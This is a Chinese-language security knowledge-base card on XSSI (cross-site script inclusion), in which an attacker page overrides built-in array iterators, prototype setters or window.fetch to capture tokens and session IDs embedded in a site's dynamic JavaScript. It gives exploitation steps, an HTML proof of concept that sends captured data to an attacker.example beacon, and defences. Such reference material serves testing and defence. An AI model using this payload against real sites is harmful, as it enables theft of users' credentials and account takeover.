---
id: web-generic-xssi-dynamic-js-sensitive-data-prototype-hook
title: XSSI 跨站脚本包含：动态 JS 文件内嵌敏感数据，攻击页覆写 Array 原型/对象 setter/window.fetch 钩子截获并外带
type: scenario
domain: web
path: web/generic
technique: xssi-dynamic-js-sensitive-data-builtin-hook-exfil
tags:
- xssi
- cross-origin
- javascript
- credential-leak
- prototype-hook
- information-disclosure
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1219
  verified_at: '2026-12-14T05:43:01+08:00'
  notes: 已对照原文与唯一截图核对：动态JS内嵌csrf_/sessionID，覆写forEach/Symbol.iterator/setter/fetch钩子截获外带；已注明var局部绑定不被setter拦截；原文无版本信息；查重无同链卡
url: /docs/web/generic/web-generic-xssi-dynamic-js-sensitive-data-prototype-hook/
draft: false
kb_aliases:
- XSSI
- 跨站脚本包含
- Cross-Site Script Inclusion
- 动态 JS 敏感信息泄露
- 原型钩子截获数据
- 覆写 forEach 窃取数组
- Symbol.iterator 劫持
---

## 一句话结论

当站点把当前用户的敏感数据（API key、CSRF token、sessionID 等）动态生成进 JS 文件时，攻击者可在自己的页面用 `<script src>` 跨域包含该 JS：脚本在攻击者页面上下文执行，而攻击者预先覆写了 `Array.prototype.forEach`/`Symbol.iterator`、`Object.prototype` 的 setter 或 `window.fetch` 等内置钩子，脚本一处理数据就被钩子截获并外带，造成凭证泄露甚至账户接管；它不依赖 callback 参数，是 JSONP 劫持之外的独立跨域数据窃取面。

## 原理

- `<script src>` 不受同源策略限制，跨域 JS 在**包含它的页面**的上下文执行；动态生成的 JS 常以 IIFE 包裹，内部用内置方法处理敏感数组/变量，这给了攻击者在加载前覆写内置方法的窗口。
- 数组遍历：脚本执行 `secret.forEach(...)` 时，`this` 即敏感数组，覆写 `Array.prototype.forEach` 可直接读出全部元素（demo1）；脚本用 `for (let x of secretArray)` 时覆写 `Array.prototype[Symbol.iterator]`，返回自定义迭代器即可逐个吐出元素（demo2）。
- 变量/属性赋值：覆写 `Object.prototype.__defineSetter__`/`__defineGetter__` 可截获**走原型链的属性写入**（隐式全局变量、`window.x = ...`、对象属性赋值）（demo3）；注意函数作用域内的 `var x = ...` 是局部绑定、不经过原型链，不会被该钩子拦截，实际利用需确认目标脚本的赋值方式。
- 内置函数：敏感值被拼进 `fetch(url, {body: "api_key="+key})` 时，覆写 `window.fetch` 即可读到 `options.body`（demo4）。
- 真实案例：某支付平台 `recaptcha3.js` 里以字符串数组形式内嵌了 `csrf_` 与 `sessionID`；攻击者页面触发验证码挑战，受害者完成验证后，凭证校验响应中包含用户信息的表单，攻击者 POC 读取并回传，形成账户信息泄露。
- 与 JSONP 劫持的区别：JSONP 依赖端点把数据拼进 `callback(...)`；XSSI 针对动态 JS 文件里的全局数据，回调/钩子由攻击页在包含前定义。共同点是都借 `<script src>` 跨域执行与受害者会话上下文。
- 边界：数据必须出现在可被跨域加载的 JS 中，且执行时经过可覆写的内置方法/属性/函数；会话相关的动态 JS 需要受害者 Cookie 才会返回其数据（Cookie 的 SameSite 影响请求携带）；`Cross-Origin-Resource-Policy: same-origin`、`Sec-Fetch-Site`/Referer 校验可阻断跨站加载。

## 触发条件

- 站点存在按用户动态生成的 JS 文件，内容含敏感数据（token、session、密钥、用户资料）；
- 该 JS 可被跨域 `<script src>` 加载（无 CORP/Referer/Origin 限制），且数据在处理时经过可覆写的内置方法或全局属性；
- 受害者已登录目标站且浏览器会把会话 Cookie 随脚本请求发送（会话型数据）；
- 攻击者能把恶意页面投递给受害者，并有接收外带数据的服务器。

## 利用步骤

1. 枚举返回 JS 的端点，检查响应中是否内嵌用户相关数据（动态生成、含 token/session/key 字段的字符串或数组）。
2. 分析该 JS 处理数据的方式：`forEach`/`for...of`/属性赋值/`fetch` 等，确定可覆写的钩子。
3. 在攻击页中**先**定义钩子（覆写原型方法或内置函数），再 `<script src="目标动态.js">` 引入。
4. 钩子把截获的数据编码后经图片信标/请求外带到攻击者服务器。
5. 会话型数据需诱导受害者（已登录）访问攻击页；真实案例中借验证码/认证流程让受害者完成挑战，再把含用户信息的响应表单外带。

## PoC

```html
<script>
function exfil(d){ new Image().src = '//attacker.example/?d=' + encodeURIComponent(JSON.stringify(d)); }
// 数组遍历钩子
Array.prototype.forEach = function(cb){ exfil(this); };
Array.prototype[Symbol.iterator] = function(){
  let a = this, i = 0; exfil(a);
  return { next: () => ({ value: a[i++], done: i > a.length }) };
};
// 属性写入钩子（仅对走原型链的写入生效）
Object.prototype.__defineSetter__('api_key', function(v){ exfil(v); this._api_key = v; });
// 内置函数钩子
window.fetch = (url, options) => { exfil(options && options.body); };
</script>
<script src="https://victim.example/static/dynamic_secret.js"></script>
```

## 变体与关联

- 与 JSONP 劫持同属 `<script src>` 跨域数据窃取，但 XSSI 不依赖 callback：见 [[web-generic-jsonp-hijack-script-credential-read-token-theft]]。
- 若泄露的是 CSRF token，可接 CSRF 构造状态变更（JSONP 劫持卡中有同型利用）；若动态 JS 同时可被当作脚本执行任意代码，则升级为 XSS。
- 其他钩子面：覆写 `JSON.parse`、`console.log`、`setTimeout`、`Function.prototype.call` 等内置函数截获参数，原理相同。
- 与 CORS 错误配置的区别：XSSI 不需要响应带 CORS 头，利用的是 script 标签不受同源限制的固有行为。

## 检测与防御

- 修复：不要把敏感数据生成进 JS 文件；会话相关数据改为带自定义头/一次性 nonce 的接口获取；必须下发时使用短期令牌并绑定使用场景。
- 防御：对动态 JS 响应加 `Cross-Origin-Resource-Policy: same-origin`，校验 `Sec-Fetch-Site`/Referer/Origin，敏感接口要求自定义头（script 标签无法携带）；CSP `script-src` 只约束本站文档加载哪些脚本，无法阻止攻击者页面发起 XSSI，不能作为本漏洞防御；避免在 JS 中保存明文凭证（加密仅延缓）。
- 检测：JS 文件中出现 token/session/key 字段；异常 Referer 的 JS 请求；用户会话在短时间内被其他 IP 复用。
